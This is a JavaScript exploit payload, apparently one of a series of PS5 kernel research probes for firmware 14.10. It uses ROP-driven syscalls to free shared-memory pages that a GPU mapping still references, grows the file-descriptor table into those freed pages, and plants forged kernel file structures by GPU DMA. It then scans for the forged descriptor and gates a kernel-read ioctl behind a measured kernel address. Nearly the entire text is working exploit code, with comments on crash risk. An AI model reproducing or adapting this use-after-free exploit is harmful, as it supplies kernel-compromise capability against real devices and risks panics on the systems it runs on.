// p924 -- fd-table reclaim: grow the table past 8,220 descriptors so its tail page
// lands on pages freed by ftruncate(0) of two shm donors (bench hex0x42424242, 2026-12-19).
//
// This is the FIRST HALF of the D1 probe (ps5-d1-design-mapa-rounds-2026-12-19.md).
// It runs rounds 0-15: setup, dup growth, COW+ftruncate, post-dup growth, and the GPU DMA
// copy that plants fake struct files in the freed pages. It does NOT yet do the F_GETFL scan
// or the ioctl kernel read (rounds 16-17); those depend on knowing shm_ops for 14.10.
//
// WHAT IT PROVES ON ITS OWN: the fd table grew past 8,220 and the GPU DMA copy of the
// source page into the freed victim was accepted on 14.10. The beacons record every fd count,
// every mmap/mprotect/ftruncate return, and the GPU submit return. If the GPU submit copies
// (the p922 question, answered before this probe runs), then after round 15 the freed pages
// hold our bytes. The next probe reads them.
//
// DEPENDS ON: p922 answering GPU_SEES_GPU_PAGE (or p923 for the fallback).
// DEPENDS ON: the bench harness with raw items and round cap >= 16 (PR #5).
//
// Prior art: MotoSquid/PS5-14.00-Debug-Menu payload.probe722.js rounds 0-15 (fcc8bd14),
// adapted for the bench harness model (rop.bench-ext.js, boot.bench-ext.js).
// SESSION_2026-12-14 sections 7, 8, 9; ps5-d1-design-mapa-rounds-2026-12-19.md.
//
// CRASH_CLASS: HIGH -- mprotect(COW) + ftruncate(0) may crash if the stale PTE is not handled,
// the GPU submit may crash if 14.10 differs from 14.00, and the round-17 ioctl dispatches
// through the forged file's f_ops (kern_ioctl -> fp->f_ops->fo_ioctl): a wrong f_ops is an
// indirect CALL through a bad kernel table = panic, not a read. The ioctl is therefore gated on
// a MEASURED 14.10 shm_ops (round 16/17); without it the probe runs the reclaim + F_GETFL scan
// only and withholds the ioctl. No kernel write.
//
// usage: install as payload.js in the galberik tree, serve from the bench host.
//        dry-run: node tools/tests/test_p924_fd_table_reclaim_logic.js
'use strict';

const P924_DUP_PRE = 4000;
const P924_DUP_POST = 4220;
const P924_TOTAL_DUPS = P924_DUP_PRE + P924_DUP_POST;

function p924_run() {
  const T = native_context.targets;
  const R = globalThis.POC_ROUND || 0;
  if (R === 0) globalThis.POC_ROUNDS = 18;

  if (!globalThis.P924) {
    globalThis.P924 = {
      // syscall numbers
      OPEN: 5, SHM_OPEN: 482, FTRUNCATE: 480, MMAP: 477, MPROTECT: 74, MLOCK: 203,
      READ: 3, WRITE: 4, LSEEK: 478, DUP: 41, SOCKETPAIR: 135, IOCTL: 54,
      NANOSLEEP: 240, CLOSE: 6, GETPID: 20,
      // flags
      PROT_R: 1, PROT_W: 2, PROT_GPU_R: 0x10, PROT_GPU_W: 0x20,
      MAP_PRIVATE: 0x2, MAP_FIXED: 0x10, MAP_ANON: 0x1000, MAP_SHARED: 0x1,
      SHMT: 0x202, SHMBIG: 0x200000, O_RDWR: 2,
      GC_SUBMIT: 0xc0108102,
      // layout
      P: 0x600D00000, P2: 0x601200000,
      DST: 0x600010000, CMD: 0x600000000, SRC: 0x601700000,
      PAGES: 256, SZ: 0x4000,
      VPLEN: 256 * 0x4000,
      SRC_LEN: 0x15000,
      DST_LEN: 3 * 256 * 0x4000,
      // source page offsets for fake struct files (4 slots, 0x30 bytes each)
      FAKE_OFF: [0x100, 0x130, 0x160, 0x190],
      FAKE_FLAGS: 0x1234567b,
      FAKE_REFCOUNT: 0x10,
      // struct file layout (FreeBSD, same since 12.x; confirmed on 14.00 by probe722)
      FILE_F_DATA: 0x00, FILE_F_OPS: 0x08, FILE_F_FLAG: 0x24, FILE_F_COUNT: 0x28,
      // shm_ops RVA: the ioctl 0x4004a101 handler reads u32 at f_data + 0xbc.
      // Default = 14.00 value (probe722 L117: 0xffffffff8277fc98 - KERNBASE 0xffffffff80000000).
      // On 14.10 this may differ; the first run shows whether the read makes sense.
      SHM_OPS_RVA: 0x0277fc98,
      // the ioctl command that reads u32 from f_data + 0xbc (shm_mmap_ioctl)
      SHM_IOCTL_CMD: 0x4004a101,
      // the read offset inside the shm object (shm_mmap_ioctl reads at this offset)
      SHM_READ_OFF: 0xbc,
      // F_GETFL syscall number
      FCNTL: 92, F_GETFL: 3,
      PAT: 0x4141414141414141n,
      // PM4 (corrected: count-5 header = 7 dwords, gpu.lua convention)
      HDR: 0xc0055002n, CTRL: 0x8c00c000n,
      // state
      gcFd: -1, shmFd: -1, shm2Fd: -1, xferFd: -1, sv0: -1, sv1: -1, zeroFd: -1,
      firstDup: -1, lastDup: -1, preEndFd: -1, stop: false, phase: 'init',
    };
    // allocate buffers lazily (after priming, per section 9.5)
  }
  const K = globalThis.P924;
  const P = globalThis.POC_PREV || [];
  const sc = (id, args, tag) => ({ rax: id, address: T.syscall_wrapper, args: args || [], tag });
  const err = (tag) => ({ address: T.errno_fn, args: [], tag: tag || 'errno' });
  const store = (val, addr) => ({ rax: val, address: T.store_rax, args: [addr] });
  const dupRaw = (fd, count) => {
    const arr = [];
    for (let i = 0; i < count; i++) arr.push(T.pop_rax, 41, T.pop_rdi, fd, T.syscall_wrapper);
    return arr;
  };
  const code = (ret, e) => (ret === -1 || (typeof ret === 'bigint' && ret === 0xffffffffffffffffn)) ? String(e) : '0';

  // ---- Round 0: open fds ----
  if (R === 0) {
    // allocate buffers now (round 0, before priming fds)
    K.gcPath = malloc(16); write_string(K.gcPath, '/dev/gc');
    K.zeroPath = malloc(16); write_string(K.zeroPath, '/dev/zero');
    K.pat = malloc(K.SZ); for (let o = 0; o < K.SZ; o += 8) write64(K.pat + o, K.PAT);
    K.srcBuf = malloc(K.SZ);
    K.pm4 = malloc(0x2000);
    K.pm4P2 = malloc(0x2000);
    K.pm4W = malloc(0x40);
    K.sv = malloc(8);
    K.sleep50 = malloc(16); write64(K.sleep50, 0n); write64(K.sleep50 + 8, 50000000n);
    K.submitBuf = malloc(0x18);
    K.ibRec = malloc(0x18);
    K.submitBufW = malloc(0x18);
    K.ibRecW = malloc(0x18);

    // build PM4 read packets (src=P->DST, src=P2->DST+2*VPLEN)
    p924_buildReadPm4(K.pm4, K.P, K.DST);
    p924_buildReadPm4(K.pm4P2, K.P2, K.DST + 2 * K.VPLEN);
    // build PM4 single-page write packet (src=SRC->page24 in victim)
    p924_buildWritePm4(K.pm4W, K.SRC, 0); // dst filled later

    // ibd and submit arg -- qword-aligned layout (the lint reads u64 at +0, +8, +16)
    write64(K.ibRec, 0xc0023f00n); write64(K.ibRec + 8, BigInt(K.CMD)); write64(K.ibRec + 16, BigInt(K.PAGES * 7));
    write64(K.submitBuf, 0x0000000100000000n); write64(K.submitBuf + 8, BigInt(K.ibRec));
    // ibd and submit arg for the single-page write
    write64(K.ibRecW, 0xc0023f00n); write64(K.ibRecW + 8, BigInt(K.CMD)); write64(K.ibRecW + 16, 7n);
    write64(K.submitBufW, 0x0000000100000000n); write64(K.submitBufW + 8, BigInt(K.ibRecW));

    return [
      sc(K.OPEN, [K.gcPath, K.O_RDWR], 'open_gc'),
      sc(K.SHM_OPEN, [1, K.SHMT | K.SHMBIG, 0x180], 'shm'),
      sc(K.SHM_OPEN, [1, K.SHMT, 0x180], 'xfer'),
      sc(K.SHM_OPEN, [1, K.SHMT | K.SHMBIG, 0x180], 'shm2'),
      sc(K.SOCKETPAIR, [1, 1, 0, K.sv], 'socketpair'),
      sc(K.OPEN, [K.zeroPath, 0], 'open_zero'),
      err(),
    ];
  }

  // ---- Round 0 results ----
  if (R === 1) {
    if (K.stop) return [err()];
    const e0 = P.length > 7 ? read32(Number(P[7])) : -1;
    K.gcFd = Number(BigInt.asIntN(64, P[1]));
    K.shmFd = Number(BigInt.asIntN(64, P[2]));
    K.xferFd = Number(BigInt.asIntN(64, P[3]));
    K.shm2Fd = Number(BigInt.asIntN(64, P[4]));
    const svRet = Number(BigInt.asIntN(64, P[5]));
    K.zeroFd = Number(BigInt.asIntN(64, P[6]));
    if (svRet === 0) { K.sv0 = read32(K.sv); K.sv1 = read32(K.sv + 4); }
    if (K.gcFd < 0 || K.shmFd < 0 || K.xferFd < 0 || K.shm2Fd < 0 || K.zeroFd < 0 || svRet !== 0) {
      K.stop = true;
      beacon('P924_STOP', 'round=1|reason=open_failed|gc=' + K.gcFd + '|shm=' + K.shmFd +
        '|xfer=' + K.xferFd + '|shm2=' + K.shm2Fd + '|sv=' + svRet + '|zero=' + K.zeroFd + '|e=' + e0);
      return [err()];
    }
    beacon('P924_R0', 'gc=' + K.gcFd + '|shm=' + K.shmFd + '|xfer=' + K.xferFd +
      '|shm2=' + K.shm2Fd + '|sv0=' + K.sv0 + '|sv1=' + K.sv1 + '|zero=' + K.zeroFd);

    // Round 1: fill shm, maps, mlock, first dups, PM4 load, submit
    const calls = [];
    // fill shm1 with pattern (256 × write)
    const rawFill = [];
    for (let i = 0; i < K.PAGES; i++)
      rawFill.push(T.pop_rax, 4, T.pop_rdi, K.shmFd, T.pop_rsi, K.pat, T.pop_rdx, K.SZ, T.syscall_wrapper);
    calls.push({ raw: rawFill, tag: 'fill1' });
    // ftruncate xfer + write pattern + seek
    calls.push(sc(K.FTRUNCATE, [K.xferFd, K.SZ], 'truncXfer'));
    calls.push(sc(K.WRITE, [K.xferFd, K.pat, K.SZ], 'writeXfer'));
    calls.push(sc(K.LSEEK, [K.xferFd, 0, 0], 'seekXfer'));
    // ftruncate shm2
    calls.push(sc(K.FTRUNCATE, [K.shm2Fd, K.VPLEN], 'truncShm2'));
    // map P (shm1, GPU_R, MAP_PRIVATE)
    calls.push(sc(K.MMAP, [K.P, K.VPLEN, K.PROT_R | K.PROT_GPU_R, K.MAP_PRIVATE | K.MAP_FIXED, K.shmFd, 0], 'mmapP'));
    // map DST (anon, GPU_RW)
    calls.push(sc(K.MMAP, [K.DST, K.DST_LEN, K.PROT_R | K.PROT_W | K.PROT_GPU_R | K.PROT_GPU_W,
      K.MAP_PRIVATE | K.MAP_ANON | K.MAP_FIXED, -1, 0], 'mmapDST'));
    // map CMD (anon, GPU_R)
    calls.push(sc(K.MMAP, [K.CMD, K.SZ, K.PROT_R | K.PROT_W | K.PROT_GPU_R,
      K.MAP_PRIVATE | K.MAP_ANON | K.MAP_FIXED, -1, 0], 'mmapCMD'));
    // map SRC (anon, GPU_RW)
    calls.push(sc(K.MMAP, [K.SRC, K.SRC_LEN, K.PROT_R | K.PROT_W | K.PROT_GPU_R | K.PROT_GPU_W,
      K.MAP_PRIVATE | K.MAP_ANON | K.MAP_FIXED, -1, 0], 'mmapSRC'));
    // zero DST, CMD, SRC
    calls.push(sc(K.READ, [K.zeroFd, K.DST, K.DST_LEN], 'zeroDST'));
    calls.push(sc(K.READ, [K.zeroFd, K.CMD, K.SZ], 'zeroCMD'));
    calls.push(sc(K.READ, [K.zeroFd, K.SRC, K.SZ], 'zeroSRC'));
    // mlock P
    calls.push(sc(K.MLOCK, [K.P, K.VPLEN], 'mlockP'));
    // first dup
    calls.push(sc(K.DUP, [K.zeroFd], 'dupFirst'));
    // 150 raw dups
    calls.push({ raw: dupRaw(K.zeroFd, 150), tag: 'd1' });
    // load PM4 into CMD via socketpair
    calls.push(sc(K.WRITE, [K.sv0, K.pm4, K.PAGES * 0x1c], 'writeCmdR1'));
    calls.push(sc(K.READ, [K.sv1, K.CMD, K.PAGES * 0x1c], 'readCmdR1'));
    // GPU submit (read all pages)
    calls.push(sc(K.IOCTL, [K.gcFd, K.GC_SUBMIT, K.submitBuf], 'submitR1'));
    calls.push(sc(K.NANOSLEEP, [K.sleep50, 0], 'sleepR1'));
    calls.push(err());
    return calls;
  }

  // ---- Round 2: fill shm2, map P2, mlock, 240 dup ----
  if (R === 2) {
    if (K.stop) return [err()];
    const calls = [];
    const rawFill2 = [];
    for (let i = 0; i < K.PAGES; i++)
      rawFill2.push(T.pop_rax, 4, T.pop_rdi, K.shm2Fd, T.pop_rsi, K.pat, T.pop_rdx, K.SZ, T.syscall_wrapper);
    calls.push({ raw: rawFill2, tag: 'fill2' });
    calls.push(sc(K.MMAP, [K.P2, K.VPLEN, K.PROT_R | K.PROT_GPU_R, K.MAP_PRIVATE | K.MAP_FIXED, K.shm2Fd, 0], 'mmapP2'));
    calls.push(sc(K.MLOCK, [K.P2, K.VPLEN], 'mlockP2'));
    calls.push({ raw: dupRaw(K.zeroFd, 240), tag: 'd2' });
    calls.push(err());
    return calls;
  }

  // ---- Rounds 3-7: 680 dup/round ----
  if (R >= 3 && R <= 7) {
    if (K.stop) return [err()];
    return [{ raw: dupRaw(K.zeroFd, 680), tag: 'd' + R }, err()];
  }

  // ---- Round 8: 208 dup + mark ----
  if (R === 8) {
    if (K.stop) return [err()];
    return [{ raw: dupRaw(K.zeroFd, 208), tag: 'dPre' }, sc(K.DUP, [K.zeroFd], 'dupPreEnd'), err()];
  }

  // ---- Round 9: 82 dup, COW, ftruncate(0), 598 dup ----
  if (R === 9) {
    if (K.stop) return [err()];
    const calls = [];
    calls.push({ raw: dupRaw(K.zeroFd, 82), tag: 'd9a' });
    // mprotect COW on P (triggers copy-on-write, the kernel copies the pages)
    calls.push(sc(K.MPROTECT, [K.P, K.VPLEN, K.PROT_R | K.PROT_W | K.PROT_GPU_R], 'mprotectCOW'));
    // raise to GPU_W (the page can now receive a GPU write)
    calls.push(sc(K.MPROTECT, [K.P, K.VPLEN, K.PROT_R | K.PROT_W | K.PROT_GPU_R | K.PROT_GPU_W], 'mprotectGPUW'));
    // ftruncate(0): the shm's backing pages are FREED; GPU PTE still maps them
    calls.push(sc(K.FTRUNCATE, [K.shmFd, 0], 'trunc0'));
    // same for shm2
    calls.push(sc(K.MPROTECT, [K.P2, K.VPLEN, K.PROT_R | K.PROT_W | K.PROT_GPU_R], 'mprotectCOW2'));
    calls.push(sc(K.MPROTECT, [K.P2, K.VPLEN, K.PROT_R | K.PROT_W | K.PROT_GPU_R | K.PROT_GPU_W], 'mprotectGPUW2'));
    calls.push(sc(K.FTRUNCATE, [K.shm2Fd, 0], 'trunc2'));
    // post-free dup: these grow the fd table into the freed pages
    calls.push({ raw: dupRaw(K.zeroFd, 598), tag: 'd9b' });
    calls.push(err());
    return calls;
  }

  // ---- Rounds 10-14: 680 dup/round ----
  if (R >= 10 && R <= 14) {
    if (K.stop) return [err()];
    return [{ raw: dupRaw(K.zeroFd, 680), tag: 'd' + R }, err()];
  }

  // ---- Round 15: last dups, GPU DMA copy of source page into victim ----
  if (R === 15) {
    if (K.stop) return [err()];
    const calls = [];
    // 139 final dups (total reaches ~8,220)
    calls.push({ raw: dupRaw(K.zeroFd, 98), tag: 'd15a' });
    calls.push({ raw: dupRaw(K.zeroFd, 41), tag: 'd15b' });
    calls.push(sc(K.DUP, [K.zeroFd], 'dupEnd'));
    // load PM4 for both donors (read direction: freed pages -> DST)
    calls.push(sc(K.WRITE, [K.sv0, K.pm4, K.PAGES * 0x1c], 'writeCmdR15'));
    calls.push(sc(K.READ, [K.sv1, K.CMD, K.PAGES * 0x1c], 'readCmdR15'));
    calls.push(sc(K.IOCTL, [K.gcFd, K.GC_SUBMIT, K.submitBuf], 'submitR15'));
    calls.push(sc(K.NANOSLEEP, [K.sleep50, 0], 'sleepR15'));
    calls.push(sc(K.WRITE, [K.sv0, K.pm4P2, K.PAGES * 0x1c], 'writeCmdR15b'));
    calls.push(sc(K.READ, [K.sv1, K.CMD, K.PAGES * 0x1c], 'readCmdR15b'));
    calls.push(sc(K.IOCTL, [K.gcFd, K.GC_SUBMIT, K.submitBuf], 'submitR15b'));
    calls.push(sc(K.NANOSLEEP, [K.sleep50, 0], 'sleepR15b'));
    calls.push(err());
    return calls;
  }

  // ---- Round 16: build source page with fake files, GPU write, F_GETFL scan ----
  if (R === 16) {
    if (K.stop) return [err()];
    // The slide comes from p901's AF_ROUTE leak (measured before this probe runs).
    if (!K.slide) K.slide = 0n;
    // f_ops is CALLED by the kernel: kern_ioctl -> fp->f_ops->fo_ioctl(...). A wrong f_ops is an
    // indirect call through a bad kernel table = panic, NOT a read that returns -1. The 14.00
    // shm_ops RVA is not a 14.10 address (record sec 7.3/7.4), so the round-17 ioctl is withheld
    // unless a MEASURED 14.10 shm_ops was injected as globalThis.P924_SHM_OPS_14_10 (from the
    // GPU-DMA bootstrap read, p926). Planting f_ops here and running the F_GETFL scan is still
    // safe: F_GETFL reads f_flag through fget/fdrop and never dispatches through f_ops, and
    // f_count is held at 0x10 so fdrop never reaches fo_close.
    K.measuredShmOps = (typeof globalThis.P924_SHM_OPS_14_10 === 'bigint') ? globalThis.P924_SHM_OPS_14_10 : null;
    K.shmOps = (K.measuredShmOps !== null)
      ? K.measuredShmOps
      : (BigInt(K.SHM_OPS_RVA) + 0xffffffff80000000n + K.slide);
    // Build the source page with 4 fake struct files at FAKE_OFF[0..3].
    // Each slot's f_data points to a different target so the first read discovers
    // the kernel layout. Slot 0: read shm_ops table itself (f_data = shmOps - SHM_READ_OFF).
    // Slot 1: spare (f_data = 0). NOTE: a null/unmapped f_DATA may make the handler return -1,
    //         but that is only reached once f_OPS is a correct shm_ops and shm_ioctl runs; a
    //         wrong f_ops panics in the dispatch before f_data is ever read. "spare" != "safe".
    // Slot 2: spare. Slot 3: spare.
    const targets = [
      K.shmOps - BigInt(K.SHM_READ_OFF),   // slot 0: reads the first u32 of shm_ops
      0n,                                     // slot 1: null (guard: ioctl returns -1/EFAULT)
      0n,                                     // slot 2: spare
      0n,                                     // slot 3: spare
    ];
    // Plant the fake files in srcBuf
    for (let i = 0; i < K.FAKE_OFF.length; i++) {
      const off = K.FAKE_OFF[i];
      write64(K.srcBuf + off + K.FILE_F_DATA, targets[i]);
      write64(K.srcBuf + off + K.FILE_F_OPS, K.shmOps);
      write32(K.srcBuf + off + 0x20, 0);
      write32(K.srcBuf + off + K.FILE_F_FLAG, (K.FAKE_FLAGS & ~0xff00) | ((i & 0xff) << 8));
      write32(K.srcBuf + off + K.FILE_F_COUNT, K.FAKE_REFCOUNT);
    }
    const calls = [];
    // Write srcBuf to SRC via xferFd (lseek, write, lseek, read into SRC)
    calls.push(sc(K.LSEEK, [K.xferFd, 0, 0], 'srcSeek1'));
    calls.push(sc(K.WRITE, [K.xferFd, K.srcBuf, K.SZ], 'srcWrite'));
    calls.push(sc(K.LSEEK, [K.xferFd, 0, 0], 'srcSeek2'));
    calls.push(sc(K.READ, [K.xferFd, K.SRC, K.SZ], 'srcRead'));
    // Load PM4 write command (single page from SRC to victim page via stale PTE)
    // We need to know WHICH page in the victim to target. For now, page 0 of donor P.
    // On the console, poc_prepare would scan DST to find the tail page; in the dry-run,
    // we target P + 0 (the first page of the freed donor).
    calls.push(sc(K.WRITE, [K.sv0, K.pm4W, 0x1c], 'writeCmdW'));
    calls.push(sc(K.READ, [K.sv1, K.CMD, 0x1c], 'readCmdW'));
    calls.push(sc(K.IOCTL, [K.gcFd, K.GC_SUBMIT, K.submitBufW], 'submitW'));
    calls.push(sc(K.NANOSLEEP, [K.sleep50, 0], 'sleepW'));
    // F_GETFL scan: check fds at multiples of 1024 (the probe722 pattern)
    K.candFds = [];
    for (let c = 1024; c <= 8192; c += 1024) K.candFds.push(c);
    for (let i = 0; i < K.candFds.length; i++) {
      calls.push(sc(K.FCNTL, [K.candFds[i], K.F_GETFL, 0], 'gf' + i));
    }
    calls.push(err());
    return calls;
  }

  // ---- Round 17: read the results of the F_GETFL scan and do ioctl reads ----
  if (R === 17) {
    if (K.stop) return [err()];
    // Parse the F_GETFL results from POC_PREV
    // The scan calls start after: srcSeek1, srcWrite, srcSeek2, srcRead, writeCmdW, readCmdW,
    // submitW, sleepW = 8 standard calls + getpid = 9 result slots before the gf calls.
    // But some of those are raw... no, they're all standard. So gf0 is at index 9 in results.
    const scanBase = 9; // getpid(0) + 8 calls before the gf series
    K.hitFd = -1;
    K.hitSlot = -1;
    const fgetflExpected = (flags) => (((flags - 1) >>> 0) + ((flags >>> 18) & 1)) >>> 0;
    for (let i = 0; i < K.candFds.length; i++) {
      const got = Number(P[scanBase + i] || 0n);
      const want0 = fgetflExpected((K.FAKE_FLAGS & ~0xff00) | (0 << 8)); // slot 0's flags
      // Check if any slot's expected value matches
      for (let s = 0; s < K.FAKE_OFF.length; s++) {
        const slotFlags = (K.FAKE_FLAGS & ~0xff00) | ((s & 0xff) << 8);
        if (got === fgetflExpected(slotFlags)) {
          K.hitFd = K.candFds[i];
          K.hitSlot = s;
          break;
        }
      }
      if (K.hitFd >= 0) break;
    }
    beacon('P924_SCAN', 'hitFd=' + K.hitFd + '|hitSlot=' + K.hitSlot +
      '|shmOps=0x' + K.shmOps.toString(16) + '|slide=0x' + K.slide.toString(16) +
      '|candFds=' + K.candFds.length);

    const calls = [];
    if (K.hitFd >= 0 && K.measuredShmOps !== null) {
      // A forged fd landed AND a measured 14.10 shm_ops was injected, so fo_ioctl is the real
      // shm_ioctl and the ioctl is a kernel READ (u32 at f_data + 0xbc), not a blind call.
      K.readOut = malloc(16);
      K.readOut2 = malloc(16);
      calls.push(sc(K.IOCTL, [K.hitFd, K.SHM_IOCTL_CMD, K.readOut], 'kread0'));
      calls.push(sc(K.FCNTL, [K.hitFd, K.F_GETFL, 0], 'gfAfter'));
      calls.push(err());
    } else if (K.hitFd >= 0) {
      // Reclaim confirmed, but the ioctl is WITHHELD: with no measured 14.10 shm_ops the forged
      // f_ops is a 14.00 address, and the ioctl would be an indirect call through it (panic).
      // Measure shm_ops first with the GPU-DMA bootstrap read (p926) and inject it as
      // globalThis.P924_SHM_OPS_14_10. The F_GETFL re-read below is safe (no f_ops dispatch).
      beacon('P924_BLOCKED', 'reclaim landed hitFd=' + K.hitFd + ' slot=' + K.hitSlot +
        '|ioctl withheld: no measured 14.10 shm_ops (f_ops would be called through the 14.00 table = panic)' +
        '|next=p926 GPU-DMA bootstrap read');
      calls.push(sc(K.FCNTL, [K.hitFd, K.F_GETFL, 0], 'gfAfter'));
      calls.push(err());
    } else {
      beacon('P924_NO_HIT', 'none of the candidate fds returned the planted flags');
      calls.push(err());
    }
    return calls;
  }

  // end: poc_done will fire
  return [err()];
}

function p924_buildReadPm4(buf, srcBase, dstBase) {
  for (let pg = 0; pg < 256; pg++) {
    const off = pg * 0x1c;
    const src = srcBase + pg * 0x4000;
    const dst = dstBase + pg * 0x4000;
    write32(buf + off + 0, Number(0xc0055002n));
    write32(buf + off + 4, Number(0x8c00c000n));
    write32(buf + off + 8, src & 0xffffffff);
    write32(buf + off + 12, Math.floor(src / 0x100000000));
    write32(buf + off + 16, dst & 0xffffffff);
    write32(buf + off + 20, Math.floor(dst / 0x100000000));
    write32(buf + off + 24, 0x4000);
  }
}

function p924_buildWritePm4(buf, src, dst) {
  write32(buf + 0, Number(0xc0055002n));
  write32(buf + 4, Number(0x8c00c000n));
  write32(buf + 8, src & 0xffffffff);
  write32(buf + 12, Math.floor(src / 0x100000000));
  write32(buf + 16, dst & 0xffffffff);
  write32(buf + 20, Math.floor(dst / 0x100000000));
  write32(buf + 24, 0x4000);
}

globalThis.poc_run = p924_run;
globalThis.poc_done = function() {
  const K = globalThis.P924;
  if (!K) return false;
  const R = globalThis.POC_ROUND || 0;
  if (R >= 17 || K.stop) {
    beacon('P924_DONE', 'phase=' + K.phase + '|stop=' + K.stop + '|lastDup=' + K.lastDup +
      '|gcFd=' + K.gcFd + '|shmFd=' + K.shmFd +
      '|hitFd=' + (K.hitFd || -1) + '|hitSlot=' + (K.hitSlot === undefined ? -1 : K.hitSlot) +
      '|shmOps=' + (K.shmOps ? '0x' + K.shmOps.toString(16) : 'na'));
    return true;
  }
  return false;
};
